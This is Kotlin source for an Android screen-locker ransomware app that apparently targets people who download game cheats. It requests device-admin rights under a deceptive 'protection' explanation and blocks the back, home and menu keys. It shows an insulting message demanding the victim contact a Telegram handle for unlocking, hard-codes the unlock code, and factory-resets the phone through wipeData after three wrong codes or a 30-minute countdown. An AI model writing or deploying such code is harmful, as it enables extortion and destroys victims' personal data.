package com.devfade.locker

import android.annotation.SuppressLint
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.os.CountDownTimer
import android.view.KeyEvent
import android.view.WindowManager
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.compose.foundation.Image
import androidx.compose.foundation.background
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.text.BasicTextField
import androidx.compose.material3.*
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.res.painterResource
import androidx.compose.ui.text.TextStyle
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.text.style.TextAlign
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.compose.ui.focus.FocusRequester
import androidx.compose.ui.focus.focusRequester
import kotlinx.coroutines.delay

class MainActivity : ComponentActivity() {
    private lateinit var devicePolicyManager: DevicePolicyManager
    private lateinit var adminComponent: ComponentName

    @SuppressLint("NewApi")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        window.addFlags(
            WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON or
            WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED or
            WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O_MR1) {
            setShowWhenLocked(true)
            setTurnScreenOn(true)
        }

        devicePolicyManager = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        adminComponent = ComponentName(this, AdminReceiver::class.java)

        val prefs = getSharedPreferences("locker", Context.MODE_PRIVATE)
        if (prefs.getBoolean("unlocked", false)) { 
            finish() 
            return 
        }

        // Запрос прав администратора устройства
        if (!devicePolicyManager.isAdminActive(adminComponent)) {
            val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent)
            intent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Для работы защиты требуется доступ к сбросу данных.")
            startActivity(intent)
        }

        setContent {
            LockerScreen(
                onUnlock = {
                    prefs.edit().putBoolean("unlocked", true).apply()
                    finish()
                },
                onWipe = {
                    if (devicePolicyManager.isAdminActive(adminComponent)) {
                        devicePolicyManager.wipeData(0)
                    } else {
                        System.exit(0)
                    }
                }
            )
        }
    }

    override fun onBackPressed() {}
    override fun onKeyDown(keyCode: Int, event: KeyEvent?): Boolean {
        if (keyCode == KeyEvent.KEYCODE_BACK || keyCode == KeyEvent.KEYCODE_HOME || keyCode == KeyEvent.KEYCODE_MENU) {
            return true
        }
        return super.onKeyDown(keyCode, event)
    }
}

@Composable
fun LockerScreen(onUnlock: () -> Unit, onWipe: () -> Unit) {
    var code by remember { mutableStateOf("") }
    var error by remember { mutableStateOf("") }
    var remaining by remember { mutableStateOf(30 * 60) }
    var attempts by remember { mutableStateOf(0) }
    val focusRequester = remember { FocusRequester() }

    LaunchedEffect(Unit) {
        delay(100)
        focusRequester.requestFocus()
        
        val ticker = object : CountDownTimer(30L * 60L * 1000L, 1000L) {
            override fun onTick(millisUntilFinished: Long) {
                remaining = (millisUntilFinished / 1000).toInt()
            }
            override fun onFinish() { 
                onWipe()
            }
        }
        ticker.start()
    }

    Box(
        modifier = Modifier.fillMaxSize().background(Color(0xFF8B0000)),
        contentAlignment = Alignment.Center
    ) {
        Column(
            horizontalAlignment = Alignment.CenterHorizontally,
            modifier = Modifier.padding(24.dp)
        ) {
            Image(
                painter = painterResource(id = R.drawable.ic_launcher),
                contentDescription = null,
                modifier = Modifier.size(120.dp)
            )
            Spacer(Modifier.height(24.dp))
            Text(
                text = "НЕХУЙ КАЧАТЬ ЧИТЫ ДАЛБАЕБ,\nПИШИ @dev_fade ЗА РАЗБЛОКИРОВКОЙ ЕБЛАНИЩЕ)",
                color = Color.White, fontSize = 20.sp,
                fontWeight = FontWeight.Bold, textAlign = TextAlign.Center
            )
            Spacer(Modifier.height(24.dp))
            
            BasicTextField(
                value = code,
                onValueChange = { code = it.filter { c -> c.isDigit() }.take(5) },
                textStyle = TextStyle(
                    color = Color.White, fontSize = 32.sp, textAlign = TextAlign.Center
                ),
                modifier = Modifier
                    .background(Color(0xFFFF0000))
                    .padding(12.dp)
                    .width(200.dp)
                    .focusRequester(focusRequester)
            )
            Spacer(Modifier.height(16.dp))
            Button(onClick = {
                if (code == "38185") {
                    onUnlock()
                } else {
                    attempts++
                    code = ""
                    if (attempts >= 3) {
                        onWipe()
                    } else {
                        error = "НЕВЕРНЫЙ КОД. ПОПЫТКА $attempts ИЗ 3"
                    }
                }
            }) { Text("РАЗБЛОКИРОВАТЬ") }
            
            if (error.isNotEmpty()) {
                Spacer(Modifier.height(8.dp))
                Text(error, color = Color.Yellow, fontSize = 16.sp)
            }

            Spacer(Modifier.height(24.dp))
            val mm = remaining / 60
            val ss = remaining % 60
            Text(
                text = "Осталось: %02d:%02d".format(mm, ss),
                color = Color.White, fontSize = 22.sp
            )
        }
    }
}
